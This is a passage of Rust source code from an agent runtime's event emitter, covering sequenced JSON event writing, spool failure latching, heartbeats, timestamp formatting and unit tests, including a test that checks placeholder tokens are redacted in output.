                    .map_err(|e| (DeliveryFailure::Write, e))?;
                Self::strict_write(&mut inner.stdout, line.as_bytes())?;
                self.remember_process_end(event);
                let log = self.tee(&mut inner, &line, event);
                if required {
                    log.map_err(|e| (DeliveryFailure::Write, e))?;
                }
                Ok(())
            })();
            if written.is_err() {
                self.lock_strict().partial_line = true;
            }
            return written.map_err(|(kind, error)| {
                recorder.record(kind);
                error
            });
        }
        if let Some(line) = fatal_line(event) {
            *LAST_FATAL
                .lock()
                .unwrap_or_else(std::sync::PoisonError::into_inner) = Some(line);
        }
        // chela#651 P1a: seq is assigned INSIDE the same lock that serializes
        // the write and flush, so seq order equals file/stdout order even with
        // the concurrent heartbeat thread. The assignment and both sink writes
        // happen under one critical section below; the envelope is built
        // between acquire and write using the assigned value.
        let mut inner = self
            .inner
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        if self.lock_strict().signal_closed {
            return Ok(());
        }
        if closed.is_some_and(|closed| closed.load(Ordering::Acquire) || inner.held.is_some()) {
            return Ok(());
        }
        // Fail-closed latch: after the first spool write error NOTHING more is
        // written — no later turn_end or input_ack, even if the disk recovers.
        if self.spool_failed.load(Ordering::SeqCst) {
            return Err(io::Error::other(
                "event spool failed earlier; session is fail-closed",
            ));
        }
        // chela#678: during a hold, queue everything but the ProcessStart that
        // ends it; that one is written first and the queue after it.
        if let Some(held) = inner.held.as_mut() {
            if !matches!(event, Event::ProcessStart { .. }) {
                if required {
                    return Err(io::Error::other("required event stream is held"));
                }
                held.push(event.clone());
                return Ok(());
            }
        }
        // Every held event is attempted even after a failed write (a dead
        // stdout still leaves the log-file sink, and a latched spool refuses
        // each one at once); the FIRST error is returned, so the caller's
        // delivery_failed / spool_failed reflect the whole flush.
        let held = inner.held.take();
        let mut result = self.write_locked(&mut inner, event, required);
        for queued in held.unwrap_or_default() {
            let written = self.write_locked(&mut inner, &queued, false);
            if result.is_ok() {
                result = written;
            }
        }
        // Progress comes from a worker nobody joins: latch its failure before another thread
        // can write the end of the turn and then ask `delivery_failed`.
        if closed.is_some() && matches!(&result, Err(e) if e.kind() != io::ErrorKind::BrokenPipe) {
            self.delivery_failed.store(true, Ordering::Relaxed);
        }
        result
    }

    /// chela#678: hold every event until the next `ProcessStart`, which is then
    /// written first (taking the next seq — 0 on a fresh emitter) with the held
    /// events after it in their original order. Framed sessions call this before
    /// building the runtime, whose non-fatal startup events (`policy_waived`,
    /// `mcp_init_failed`) would otherwise take seq 0. A hold that is never ended
    /// writes nothing, so every hold must be ended by a `ProcessStart`.
    pub fn hold_until_process_start(&self) {
        self.inner
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner)
            .held = Some(Vec::new());
    }

    /// One event under the already-held emitter lock: assign its seq and write it
    /// to the spool, or to stdout and the log file.
    fn write_locked(
        &self,
        inner: &mut EmitterInner,
        event: &Event,
        required: bool,
    ) -> io::Result<()> {
        if self.spool_failed.load(Ordering::SeqCst) {
            return Err(io::Error::other(
                "event spool failed earlier; session is fail-closed",
            ));
        }
        if self.lock_strict().signal_closed {
            return Ok(());
        }
        let line = self.encode(inner, event)?;

        // chela#651 P1a: session-dir mode — the spool is the AUTHORITATIVE
        // sink and stdout is unused. A spool error latches (checked above) and
        // its cause is logged once to stderr (kernel.log when detached); the
        // supervisor then writes status failed best-effort and exits 10.
        if let Some(spool) = inner.spool.as_mut() {
            #[cfg(test)]
            test_seams::panic_if_armed(&test_seams::PANIC_SPOOL_WRITE);
            if let Err(error) = spool.append_event(&line) {
                // L2 I2: latch and stop-acting hook FIRST, then a non-panicking
                // diagnostic — stderr is kernel.log on the same (full) disk, and a
                // panicking `eprintln!` there would skip the hook and exit 101.
                self.spool_failed.store(true, Ordering::SeqCst);
                spool.notify_failure();
                let _ = writeln!(
                    crate::scrub::FinalMaskWriter::new(std::io::stderr()),
                    "chela: event spool write failed: {error} — session is fail-closed"
                );
                return Err(error);
            }
            self.remember_process_end(event);
            return Ok(());
        }

        // stdout first, under the same lock as the log write below — this is what keeps
        // the two sinks in the same order when multiple threads (main turn + heartbeat)
        // call emit concurrently.
        let stdout_result = inner
            .stdout
            .write_all(line.as_bytes())
            .and_then(|()| inner.stdout.flush());
        if let Err(error) = &stdout_result {
            // Publish a failed end before releasing the writer or attempting the log tee.
            if matches!(event, Event::ProcessEnd { .. })
                && error.kind() != io::ErrorKind::BrokenPipe
            {
                self.delivery_failed.store(true, Ordering::Relaxed);
            }
            self.lock_strict().partial_line = true;
        } else {
            self.remember_process_end(event);
        }

        let log = self.tee(inner, &line, event);
        if required {
            stdout_result.and(log)
        } else {
            stdout_result
        }
    }

    fn encode(&self, inner: &mut EmitterInner, event: &Event) -> io::Result<String> {
        let seq = inner.seq;
        inner.seq += 1;
        let mut line = serde_json::to_string(&EventEnvelope {
            seq,
            ts: iso8601_now(),
            agent: inner.agent_id.clone(),
            event,
        })
        .map_err(|error| io::Error::new(io::ErrorKind::InvalidData, error))?;
        // chela#512: the one final write of every event (stdout, spool, log, strict, terminal).
        // A token is the same byte run in the JSON as in the text (no token byte is escaped).
        if let std::borrow::Cow::Owned(masked) = scrub::final_mask(&line) {
            line = masked;
        }
        line.push('\n');
        self.last_seq.store(seq, Ordering::Relaxed);
        Ok(line)
    }

    fn strict_write(out: &mut dyn Write, bytes: &[u8]) -> Result<(), (DeliveryFailure, io::Error)> {
        out.write_all(bytes)
            .map_err(|e| (DeliveryFailure::Write, e))?;
        out.flush().map_err(|e| (DeliveryFailure::Flush, e))
    }

    // Called with the writer lock held, before another path can claim the stream.
    fn remember_process_end(&self, event: &Event) {
        if let Event::ProcessEnd { exit_code, .. } = event {
            self.lock_strict().process_end_written = Some(*exit_code);
        }
    }

    /// The delivered end code. It can wait for a thread that holds the lock.
    #[must_use]
    pub fn process_end_code(&self) -> Option<i32> {
        self.lock_strict().process_end_written
    }

    /// The delivered end code, if available without waiting on another thread.
    #[must_use]
    pub fn try_process_end_code(&self) -> Option<i32> {
        self.strict.try_lock().ok()?.process_end_written
    }

    /// chela#705: write `process_end` as the last event after a signal, waiting at
    /// most `wait` for the writer lock or the sink. A partly written line, or a terminal
    /// already written, skips it. Returns whether it was written.
    pub fn emit_signal_terminal(&self, event: &Event, wait: Duration) -> bool {
        let cancel = Arc::new(AtomicBool::new(false));
        let helper_cancel = Arc::clone(&cancel);
        let emitter = self.clone();
        let event = event.clone();
        let deadline = std::time::Instant::now() + wait;
        let (done, finished) = std::sync::mpsc::channel();
        let spawned = thread::Builder::new()
            .name("chela-signal-event".into())
            .spawn(move || {
                let result = emitter.write_signal_terminal(&event, deadline, &helper_cancel);
                let _ = done.send(result);
            });
        if spawned.is_err() {
            return false;
        }
        match finished.recv_timeout(wait) {
            Ok(result) => result,
            Err(_) => {
                cancel.store(true, Ordering::SeqCst);
                false
            }
        }
    }

    fn write_signal_terminal(
        &self,
        event: &Event,
        deadline: std::time::Instant,
        cancel: &AtomicBool,
    ) -> bool {
        let mut inner = loop {
            if cancel.load(Ordering::SeqCst) || std::time::Instant::now() >= deadline {
                return false;
            }
            match self.inner.try_lock() {
                Ok(guard) => break guard,
                Err(std::sync::TryLockError::WouldBlock) => {
                    thread::sleep(Duration::from_millis(2));
                }
                Err(std::sync::TryLockError::Poisoned(_)) => return false,
            }
        };
        if cancel.load(Ordering::SeqCst) {
            return false;
        }
        {
            let mut strict = self.lock_strict();
            let skip = strict.signal_closed
                || strict.process_end_written.is_some()
                || strict.partial_line
                || self.spool_failed();
            strict.signal_closed = true;
            if skip {
                return false;
            }
        }
        let line = match self.encode(&mut inner, event) {
            Ok(line) => line,
            Err(_) => return false,
        };
        if let Some(spool) = inner.spool.as_mut() {
            return spool
                .append_event(&line)
                .map(|()| self.remember_process_end(event))
                .is_ok();
        }
        let written = inner
            .stdout
            .write_all(line.as_bytes())
            .and_then(|()| inner.stdout.flush());
        if written.is_err() {
            self.lock_strict().partial_line = true;
            return false;
        }
        self.remember_process_end(event);
        let _ = self.tee(&mut inner, &line, event);
        true
    }

    /// Only the finisher may call this after sealing and joining producers.
    /// The owner, not the producer recorder, resolves terminal errors via Fail.
    pub fn emit_terminal(
        &self,
        task: Option<&Event>,
        end: &Event,
        text_line: Option<&str>,
        commit: impl FnOnce() -> CommitDecision,
    ) -> io::Result<()> {
        // A producer's caught panic is recorded before Admit by fail_closed_lost_event.
        // Any poison first recovered here is counted locally: the terminal is
        // already admitted, so do not submit a producer Observe at this stage.
        let mut inner = self.lock_strict_inner(None);
        let skip = self.lock_strict().signal_closed;
        let (task, end) = (task.map(wire_safe), wire_safe(end)); // chela#1295
        let events = task.as_deref().into_iter().chain([&*end]);
        let lines: Vec<_> = if skip {
            Vec::new()
        } else {
            events
                .clone()
                .map(|event| self.encode(&mut inner, event))
                .collect::<io::Result<_>>()?
        };
        if !skip {
            if let Some(line) = text_line {
                let line = scrub::final_mask(line);
                Self::strict_write(&mut io::stderr().lock(), line.as_bytes())
                    .map_err(|(_, e)| e)?;
            } else {
                let written: io::Result<()> = (|| {
                    for line in &lines {
                        inner.stdout.write_all(line.as_bytes())?;
                    }
                    inner.stdout.flush()
                })();
                if written.is_err() {
                    self.lock_strict().partial_line = true;
                }
                written?;
            }
            for event in events.clone() {
                self.remember_process_end(event);
            }
        }
        drop(inner);
        if commit() == CommitDecision::Tee && !skip {
            let mut inner = self.lock_strict_inner(None);
            for (event, line) in events.zip(lines) {
                let _ = self.tee(&mut inner, &line, event);
            }
        }
        Ok(())
    }

    fn tee(&self, inner: &mut EmitterInner, line: &str, event: &Event) -> io::Result<()> {
        if self.log_failed.load(Ordering::Relaxed) {
            return Err(io::Error::other("configured event log is disabled"));
        }
        if let Some(log_file) = inner.log_file.as_mut() {
            if let Err(error) = log_file
                .write_all(line.as_bytes())
                .and_then(|()| log_file.flush())
            {
                self.log_failed.store(true, Ordering::Relaxed);
                let _ = writeln!(
                crate::scrub::FinalMaskWriter::new(std::io::stderr()), "chela: event log write failed ({}): {error} — log disabled for remainder of session", event.type_name());
                return Err(error);
            }
        }
        Ok(())
    }

    /// Emit, recording any failure that is not the consumer going away.
    ///
    /// A broken pipe is deliberately NOT a delivery failure: the consumer chose to stop
    /// reading (`| head` is the ordinary case), and failing the process for that would break
    /// normal use. Every other error — ENOSPC, EIO, a closed file descriptor — means the
    /// stream did not reach the consumer, and the caller must not report success. Check
    /// [`Self::delivery_failed`] before returning a success code.
    pub fn emit_lossy(&self, event: &Event) {
        self.account_lossy(self.emit(event));
    }

    fn account_lossy(&self, delivered: io::Result<()>) {
        let strict = self.lock_strict().recorder.is_some();
        match delivered {
            Err(_) if strict => {}
            Ok(()) => {}
            Err(error) if error.kind() == io::ErrorKind::BrokenPipe => {}
            Err(error) => {
                self.delivery_failed.store(true, Ordering::Relaxed);
                let _ = writeln!(
                    crate::scrub::FinalMaskWriter::new(std::io::stderr()),
                    "chela: failed to emit event: {error}"
                );
            }
        }
    }

    /// True when any event failed to reach the sink, or the heartbeat thread panicked.
    ///
    /// The caller maps this to [`ExitCode::Internal`]. A delivery failure must never inherit
    /// a success code.
    #[must_use]
    pub fn delivery_failed(&self) -> bool {
        self.delivery_failed.load(Ordering::Relaxed)
    }

    /// Record an internal failure that is not itself an emit error.
    pub fn note_delivery_failure(&self) {
        // A joined producer can report teardown failure after sealing; this
        // is not a new producer write and still precedes Admit.
        let recorder = self.lock_strict().recorder.clone();
        if let Some(recorder) = recorder {
            recorder.record(DeliveryFailure::Write);
        } else {
            self.delivery_failed.store(true, Ordering::Relaxed);
        }
    }

    /// chela#651 P1d: an event was lost without a write error (a caught panic
    /// in the plan sink, or a poisoned plan registry). Fails closed like a
    /// failed write: session-dir mode latches [`Self::spool_failed`] and then
    /// runs the spool failure hook (once); stdout mode sets
    /// [`Self::delivery_failed`]. It never clears a failure.
    pub fn fail_closed_lost_event(&self) {
        let inner = self
            .inner
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        match inner.spool.as_ref() {
            Some(spool) => {
                if !self.spool_failed.swap(true, Ordering::SeqCst) {
                    spool.notify_failure();
                }
            }
            None => {
                drop(inner);
                self.note_delivery_failure();
            }
        }
    }

    /// chela#651 P1d: the plan registry's only sink. Emits inside
    /// `catch_unwind`; a caught panic, or a poisoned registry, takes
    /// [`Self::fail_closed_lost_event`] and writes one id-only line to `diag`.
    #[must_use]
    pub fn plan_event_sink(
        &self,
        diag: Box<dyn Fn(&str) + Send + Sync>,
    ) -> session_spool::plans::PlanSink {
        let diag: Arc<dyn Fn(&str) + Send + Sync> = Arc::from(diag);
        let (emitter, lost, lost_diag, log) =
            (self.clone(), self.clone(), diag.clone(), diag.clone());
        session_spool::plans::PlanSink::new(
            Box::new(move |event: &Event| {
                let emitted = std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| {
                    #[cfg(test)]
                    test_seams::panic_if_armed(&test_seams::PANIC_PLAN_EMIT);
                    emitter.emit_lossy(event);
                }));
                if emitted.is_err() {
                    emitter.fail_closed_lost_event();
                    diag(&format!(
                        "chela: plan event lost ({}); session is fail-closed",
                        session_spool::plans::describe(event)
                    ));
                }
            }),
            Box::new(move |what: &str| {
                lost.fail_closed_lost_event();
                lost_diag(&format!(
                    "chela: plan registry lost {what}; session is fail-closed"
                ));
            }),
            Box::new(move |line: &str| log(line)),
        )
    }

    /// True once a log-file write has failed and the circuit breaker (see
    /// [`Self::log_failed`]) has disabled further log writes for the rest of the session.
    /// Independent of [`Self::delivery_failed`] — a broken log never fails delivery.
    #[must_use]
    pub fn log_disabled(&self) -> bool {
        self.log_failed.load(Ordering::Relaxed)
    }

    /// Start emitting heartbeats until the returned guard is dropped.
    ///
    /// Held across the provider call, which is where a turn spends most of its wall clock
    /// and where a stall would otherwise be invisible.
    #[must_use]
    pub fn start_heartbeat(&self, gauge: Arc<AtomicU8>) -> HeartbeatGuard {
        let emitter = self.clone();
        let stop = Arc::new(AtomicBool::new(false));
        let thread_stop = stop.clone();

        let handle = thread::spawn(move || {
            let tick = Duration::from_millis(100);
            let mut waited = Duration::ZERO;
            while !thread_stop.load(Ordering::Relaxed) {
                thread::sleep(tick);
                waited += tick;
                if waited >= HEARTBEAT_INTERVAL {
                    waited = Duration::ZERO;
                    let raw = gauge.load(Ordering::Relaxed);
                    let context_pct = heartbeat_pct(raw);
                    emitter.emit_lossy(&Event::Heartbeat {
                        heartbeat_unix_secs: unix_now(),
                        context_pct,
                    });
                }
            }
        });

        HeartbeatGuard {
            stop,
            handle: Some(handle),
            emitter: self.clone(),
        }
    }
}

/// Stops the heartbeat thread when dropped.
pub struct HeartbeatGuard {
    stop: Arc<AtomicBool>,
    handle: Option<JoinHandle<()>>,
    emitter: StreamEmitter,
}

impl Drop for HeartbeatGuard {
    fn drop(&mut self) {
        self.stop.store(true, Ordering::Relaxed);
        if let Some(handle) = self.handle.take() {
            // Joining matters: an in-flight heartbeat must not land after turn_end and
            // make the stream look like it continued past the end of the turn.
            //
            // A panic payload cannot be propagated out of Drop, so it is recorded instead of
            // discarded — no path panics today, but silently swallowing it would mean a dead
            // heartbeat thread produced a clean exit, and the heartbeat is what the bench
            // stall detector reads.
            if handle.join().is_err() {
                self.emitter.note_delivery_failure();
                let _ = writeln!(
                    crate::scrub::FinalMaskWriter::new(std::io::stderr()),
                    "chela: the heartbeat thread panicked; the stream may be incomplete"
                );
            }
        }
    }
}

#[must_use]
pub fn unix_now() -> u64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map_or(0, |elapsed| elapsed.as_secs())
}

/// ISO 8601 UTC timestamp with millisecond precision: `YYYY-MM-DDTHH:MM:SS.mmmZ`.
///
/// Uses the same Hinnant civil-from-days algorithm as `chela_kernel::event_log_timestamp`,
/// extended with milliseconds from `SystemTime::subsec_millis`. One call site does not
/// justify a date crate (chela#280).
#[must_use]
pub fn iso8601_now() -> String {
    let now = match SystemTime::now().duration_since(UNIX_EPOCH) {
        Ok(d) => d,
        Err(_) => {
            use std::sync::atomic::{AtomicBool, Ordering};
            static WARNED: AtomicBool = AtomicBool::new(false);
            if !WARNED.swap(true, Ordering::Relaxed) {
                let _ = std::io::Write::write_all(
                    &mut crate::scrub::FinalMaskWriter::new(std::io::stderr()),
                    b"chela: system clock before Unix epoch - timestamps will read 1970-01-01T00:00:00.000Z\n",
                );
            }
            std::time::Duration::ZERO
        }
    };
    iso8601_from_unix(now.as_secs(), now.subsec_millis())
}

/// Format a Unix timestamp (seconds + milliseconds) as ISO 8601 UTC.
#[must_use]
fn iso8601_from_unix(unix_secs: u64, millis: u32) -> String {
    let days = i64::try_from(unix_secs / 86_400).unwrap_or(0);
    let z = days + 719_468;
    let era = if z >= 0 { z } else { z - 146_096 } / 146_097;
    let doe = u64::try_from(z - era * 146_097).unwrap_or(0);
    let yoe = (doe - doe / 1460 + doe / 36_524 - doe / 146_096) / 365;
    let year = i64::try_from(yoe).unwrap_or(0) + era * 400;
    let doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
    let mp = (5 * doy + 2) / 153;
    let day = doy - (153 * mp + 2) / 5 + 1;
    let month = if mp < 10 { mp + 3 } else { mp - 9 };
    let year = if month <= 2 { year + 1 } else { year };
    let secs_of_day = unix_secs % 86_400;
    let (hour, minute, second) = (
        secs_of_day / 3600,
        secs_of_day % 3600 / 60,
        secs_of_day % 60,
    );
    format!("{year:04}-{month:02}-{day:02}T{hour:02}:{minute:02}:{second:02}.{millis:03}Z")
}

/// Envelope that adds `ts` (ISO 8601 UTC) and `agent` (agent ID) to every emitted event.
///
/// `#[serde(flatten)]` merges the event's own fields (including its `type` tag from
/// `#[serde(tag = "type")]`) alongside `ts` and `agent` in the JSON output, so existing
/// consumers parsing by `type` continue to work while gaining two new top-level fields
/// (chela#280).
#[derive(Serialize)]
struct EventEnvelope<'a> {
    /// chela#651 P1a: monotone per-process sequence number, assigned under the
    /// emitter lock so it equals write order. Additive: parsers that ignore
    /// unknown keys are unaffected (plan "Event sequence numbers").
    seq: u64,
    ts: String,
    agent: String,
    #[serde(flatten)]
    event: &'a Event,
}

/// Create the event-log directory at `0o700` (owner read/write/execute only) on unix.
///
/// The event log is a transcript — `tool_call`/`tool_result` events carry prompts and tool
/// output verbatim — so it must not inherit the process umask on a lax host and end up
/// group- or world-readable by default (review finding, chela#181 PR #184). Matches the
/// simpler of the two patterns in `chela-providers/src/oauth.rs` (that crate's
/// `create_private_dir` additionally re-chmods an EXISTING directory and defends against
/// symlink substitution for a credential store; this is disposable observability output,
/// not a credential, so the lighter create-time-only mode is sufficient here).
#[cfg(unix)]
fn create_log_dir(dir: &Path) -> io::Result<()> {
    use std::fs::DirBuilder;
    use std::os::unix::fs::DirBuilderExt;
    DirBuilder::new().mode(0o700).recursive(true).create(dir)
}

#[cfg(not(unix))]
fn create_log_dir(dir: &Path) -> io::Result<()> {
    std::fs::create_dir_all(dir)
}

/// Create (truncating) the event-log file at `0o600` (owner read/write only) on unix — same
/// reasoning as [`create_log_dir`].
#[cfg(unix)]
fn create_log_file(path: &Path) -> io::Result<File> {
    use std::os::unix::fs::OpenOptionsExt;
    std::fs::OpenOptions::new()
        .write(true)
        .create(true)
        .truncate(true)
        .mode(0o600)
        .open(path)
}

#[cfg(not(unix))]
fn create_log_file(path: &Path) -> io::Result<File> {
    File::create(path)
}

/// chela#651 P1d: panics armed by a test, on this thread only.
#[cfg(test)]
pub(crate) mod test_seams {
    use std::cell::Cell;
    use std::thread::LocalKey;

    thread_local! {
        pub(crate) static PANIC_PLAN_EMIT: Cell<bool> = const { Cell::new(false) };
        pub(crate) static PANIC_SPOOL_WRITE: Cell<bool> = const { Cell::new(false) };
        pub(crate) static PANIC_PLAN_RECORD: Cell<bool> = const { Cell::new(false) };
    }

    pub(crate) fn panic_if_armed(seam: &'static LocalKey<Cell<bool>>) {
        assert!(!seam.with(Cell::take), "test seam armed: panic");
    }
}

#[cfg(test)]
mod tests {
    #[test]
    fn heartbeat_pct_decodes_the_gauge() {
        assert_eq!(super::heartbeat_pct(0), None);
        assert_eq!(super::heartbeat_pct(1), Some(0));
        assert_eq!(super::heartbeat_pct(43), Some(42));
    }

    use super::{
        CommitDecision, DeliveryFailure, EmitterInner, Event, ExitCode, FailureRecorder,
        StreamEmitter, HEARTBEAT_INTERVAL,
    };
    use std::fs::File;
    use std::io::{BufWriter, Write};
    use std::sync::atomic::{AtomicBool, AtomicU8};
    use std::sync::{Arc, Mutex};

    // chela#626: only FATAL errors are recorded as the startup cause. Tested on the pure
    // rule, not the process-global, which other tests in this binary also write.
    #[test]
    fn only_fatal_errors_become_the_startup_cause() {
        let error = |fatal| Event::Error {
            code: "mcp_init_failed".to_string(),
            fatal,
            message: "server x did not start".to_string(),
            class: None,
        };
        assert_eq!(super::fatal_line(&error(false)), None);
        assert_eq!(
            super::fatal_line(&error(true)).as_deref(),
            Some("[mcp_init_failed] server x did not start")
        );
        assert_eq!(super::fatal_line(&Event::TurnStart { turn: 1 }), None);
    }

    // chela#626: a clean exit through the startup channel (`--sessions`) prints nothing, and
    // stream-json never prints — only a text-mode failure does (stderr is checked e2e).
    #[test]
    fn startup_failed_passes_every_code_through() {
        use super::startup_failed;
        for code in [ExitCode::Clean, ExitCode::Internal, ExitCode::ProviderAuth] {
            assert_eq!(startup_failed(code, false), code);
            assert_eq!(startup_failed(code, true), code);
        }
    }

    /// Unique path for a test-owned log file. `process::id()` keeps separate `cargo test`
    /// invocations from colliding; the literal `name` keeps concurrently-running tests
    /// within one process from colliding with each other (same pattern as
    /// `crates/chela/src/main.rs`'s `chela_home` test helper).
    fn temp_log_path(name: &str) -> std::path::PathBuf {
        std::env::temp_dir().join(format!(
            "chela-transport-test-{name}-{}.jsonl",
            std::process::id()
        ))
    }

    /// Sink that records what was written, so tests assert on the wire bytes.
    #[derive(Clone, Default)]
    struct Recorder(Arc<Mutex<Vec<u8>>>);

    impl Recorder {
        fn text(&self) -> String {
            String::from_utf8(self.0.lock().expect("lock").clone()).expect("utf8")
        }
    }

    impl Write for Recorder {
        fn write(&mut self, buf: &[u8]) -> std::io::Result<usize> {
            self.0.lock().expect("lock").extend_from_slice(buf);
            Ok(buf.len())
        }
        fn flush(&mut self) -> std::io::Result<()> {
            Ok(())
        }
    }

    #[derive(Default)]
    struct FailureSpy(Mutex<Vec<DeliveryFailure>>);

    impl FailureRecorder for FailureSpy {
        fn record(&self, failure: DeliveryFailure) {
            self.0.lock().unwrap().push(failure);
        }
    }

    #[test]
    fn progress_rechecks_closure_under_the_writer_lock() {
        use std::sync::atomic::Ordering;

        // Progress is not queued behind a hold either: by the flush its call may have ended.
        let out = Recorder::default();
        let emitter = StreamEmitter::new(Box::new(out.clone()), "test");
        emitter.hold_until_process_start();
        let event = Event::ToolProgress {
            id: "call".into(),
            chunk: "visible".into(),
        };
        emitter.emit_open_progress(&event, &AtomicBool::new(false));
        assert_eq!(
            emitter.inner.lock().unwrap().held.as_ref().map(Vec::len),
            Some(0)
        );

        for strict in [false, true] {
            let out = Recorder::default();
            let mut emitter = StreamEmitter::new(Box::new(out.clone()), "test");
            if strict {
                emitter = emitter
                    .with_strict_delivery(Arc::new(FailureSpy::default()))
                    .unwrap();
            }
            let event = Event::ToolProgress {
                id: "call".into(),
                chunk: "visible".into(),
            };
            let closed = AtomicBool::new(false);
            emitter.emit_open_progress(&event, &closed);
            std::thread::scope(|scope| {
                let writer = emitter.inner.lock().unwrap();
                let (ready, waiting) = std::sync::mpsc::channel();
                let (emitter, event, closed) = (&emitter, &event, &closed);
                scope.spawn(move || {
                    assert!(!closed.load(Ordering::Acquire));
                    ready.send(()).unwrap();
                    emitter.emit_open_progress(event, closed);
                });
                waiting.recv().unwrap();
                // Nothing reports "blocked on the lock", so give the worker time to get there.
                // Too short a wait can only make this test weaker, never fail it.
                std::thread::sleep(std::time::Duration::from_millis(200));
                closed.store(true, Ordering::Release);
                drop(writer);
            });
            assert_eq!(out.text().lines().count(), 1);
        }
    }

    struct FlushSink(Arc<AtomicU8>, bool);

    impl Write for FlushSink {
        fn write(&mut self, bytes: &[u8]) -> std::io::Result<usize> {
            self.0.store(1, std::sync::atomic::Ordering::Relaxed);
            Ok(bytes.len())
        }

        fn flush(&mut self) -> std::io::Result<()> {
            if self.1 {
                return Err(std::io::ErrorKind::BrokenPipe.into());
            }
            self.0.store(2, std::sync::atomic::Ordering::Relaxed);
            Ok(())
        }
    }

    #[test]
    fn strict_terminal_flushes_and_commits_before_tee() {
        let path = temp_log_path("strict-order");
        let state = Arc::new(AtomicU8::new(0));
        let sink = StreamEmitter::strict_with_log(
            Box::new(FlushSink(state.clone(), false)),
            File::create(&path).unwrap(),
            "test-agent",
            Arc::new(FailureSpy::default()),
        );
        sink.seal();
        sink.emit_terminal(None, &Event::TurnStart { turn: 1 }, None, || {
            assert_eq!(state.load(std::sync::atomic::Ordering::Relaxed), 2);
            assert_eq!(std::fs::metadata(&path).unwrap().len(), 0);
            CommitDecision::Tee
        })
        .unwrap();
        assert!(std::fs::metadata(&path).unwrap().len() > 0);
        drop(sink);
        std::fs::remove_file(path).unwrap();
    }

    #[test]
    fn strict_lossy_emit_records_broken_pipe_on_flush() {
        let recorder = Arc::new(FailureSpy::default());
        let sink = StreamEmitter::new(Box::new(FlushSink(Arc::default(), true)), "test-agent")
            .with_strict_delivery(recorder.clone())
            .unwrap();
        sink.emit_lossy(&Event::TurnStart { turn: 1 });
        assert_eq!(*recorder.0.lock().unwrap(), [DeliveryFailure::Flush]);
    }

    #[test]
    fn strict_terminal_tee_failure_does_not_mask_authoritative_success() {
        let path = temp_log_path("strict-tee-failure");
        File::create(&path).unwrap();
        let stdout = Recorder::default();
        let recorder = Arc::new(FailureSpy::default());
        let sink = StreamEmitter::strict_with_log(
            Box::new(stdout.clone()),
            File::open(&path).unwrap(),
            "test-agent",
            recorder.clone(),
        );
        sink.seal();
        sink.emit_terminal(None, &Event::TurnStart { turn: 1 }, None, || {
            CommitDecision::Tee
        })
        .unwrap();
        assert_eq!(stdout.text().lines().count(), 1);
        assert!(sink.log_disabled());
        assert!(recorder.0.lock().unwrap().is_empty());
        drop(sink);
        std::fs::remove_file(path).unwrap();
    }

    #[test]
    fn strict_spool_is_rejected_at_construction() {
        let dir = temp_log_path("strict-spool");
        let emitter = StreamEmitter::session_spool(&dir, None, "test-agent").unwrap();
        let result = emitter.with_strict_delivery(Arc::new(FailureSpy::default()));
        let events = std::fs::read_to_string(dir.join("events.ndjson")).unwrap();
        std::fs::remove_dir_all(dir).unwrap();
        assert_eq!(
            result.err().map(|e| e.kind()),
            Some(std::io::ErrorKind::InvalidInput)
        );
        assert!(events.is_empty());
    }

    #[test]
    fn strict_held_emitter_is_rejected_at_construction() {
        let (emitter, stdout) = emitter();
        emitter.hold_until_process_start();
        let result = emitter.with_strict_delivery(Arc::new(FailureSpy::default()));
        assert_eq!(
            result.err().map(|e| e.kind()),
            Some(std::io::ErrorKind::InvalidInput)
        );
        assert!(stdout.text().is_empty());
    }

    #[test]
    fn strict_terminal_recovers_after_caught_producer_panic() {
        struct PanicOnce(Recorder, bool);
        impl Write for PanicOnce {
            fn write(&mut self, bytes: &[u8]) -> std::io::Result<usize> {
                assert!(!std::mem::take(&mut self.1), "producer panicked");
                self.0.write(bytes)
            }
            fn flush(&mut self) -> std::io::Result<()> {
                Ok(())
            }
        }
        let stdout = Recorder::default();
        let failures = Arc::new(FailureSpy::default());
        let emitter = StreamEmitter::new(Box::new(PanicOnce(stdout.clone(), true)), "test-agent")
            .with_strict_delivery(failures.clone())
            .unwrap();
        let event = Event::TurnStart { turn: 1 };
        let caught =
            std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| emitter.emit(&event)));
        assert!(caught.is_err());
        assert!(emitter.inner.is_poisoned());
        // Mirror the production catch handler: report the lost event before
        // the owner seals and admits its terminal outcome.
        emitter.fail_closed_lost_event();
        emitter.seal();
        emitter
            .emit_terminal(None, &event, None, || {
                assert!(emitter.delivery_failed(), "poison counted on recovery");
                assert_eq!(*failures.0.lock().unwrap(), [DeliveryFailure::Write]);
                assert_eq!(stdout.text().lines().count(), 1);
                CommitDecision::Tee
            })
            .unwrap();
        assert_eq!(*failures.0.lock().unwrap(), [DeliveryFailure::Write]);
    }

    fn emitter() -> (StreamEmitter, Recorder) {
        let recorder = Recorder::default();
        (
            StreamEmitter::new(Box::new(recorder.clone()), "test-agent"),
            recorder,
        )
    }

    /// chela#512: a Square or Docker token is masked at the one final write of every event,
    /// in any field (built at runtime, never a literal token).
    #[test]
    fn p51_square_and_docker_tokens_are_masked_on_the_wire() {
        let square = format!("sq0{}-{}", "atp", "Zq7vK9mP2xT-ab_cdefghi");
        let docker = format!("dckr_{}_{}", "pat", "Kv9wPq2RtZ7mXa4L_x-yz");
        let (emitter, out) = emitter();
        let output = format!("key {square}\n{docker}.end");
        emitter
            .emit(&Event::ToolResult {
                id: "t1".to_string(),
                output,
                is_error: false,
                status: None,
            })
            .expect("emit");
        let wire = out.text();
        assert!(!wire.contains(&square) && !wire.contains(&docker), "{wire}");
        assert!(
            wire.contains(r#""output":"key [REDACTED:square-token]\n[REDACTED:docker-token].end""#),
            "{wire}"
        );
    }

    // chela#651 P1a: every stream-json line carries a monotone `seq`, assigned
    // under the emitter lock so seq order equals write order even with the
    // concurrent heartbeat thread.
    // chela#651 P1a golden transcript: the DEFAULT (no --session-dir) wire format
    // pinned byte-for-byte, with `ts` the only normalized field (it is a clock).
    // The sequence is a representative plain-REPL lifecycle: process start, one
    // task with one turn (tool call + result), turn end, task end, process end.
    // If this test fails, the default wire format drifted — the plan's
    // "plain-line mode is byte-for-byte unchanged" invariant is broken, and the
    // change must either be reverted or re-approved as a wire-format change.
    #[test]
    fn golden_transcript_pins_the_default_wire_format() {
